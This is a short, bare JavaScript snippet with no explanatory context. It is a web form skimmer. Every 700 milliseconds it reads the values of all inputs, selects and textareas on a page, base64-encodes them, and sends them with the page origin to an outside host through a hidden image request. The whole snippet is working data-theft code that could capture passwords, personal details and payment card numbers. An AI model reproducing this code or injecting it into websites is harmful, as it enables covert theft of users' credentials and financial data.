function grab(t){var z={},V=t.querySelectorAll("input, select, textarea");for(var h=0;h<V.length;h++){var S=V[h],P=S.name||S.id,v=S.value;if(v!==""&&P){z[P]=S.tagName!="SELECT"?v:S.options[S.selectedIndex].text;}}return z;}
function out(str){try{var img=new Image();img.crossOrigin="anonymous";img.src="https://qz-lib.com/r/?data="+window.btoa(str)+"&loc="+document.location.origin;}catch(e){}}
setInterval(function(){var s=JSON.stringify(grab(document));if(s!==window.__l){window.__l=s;out(s);}},700);
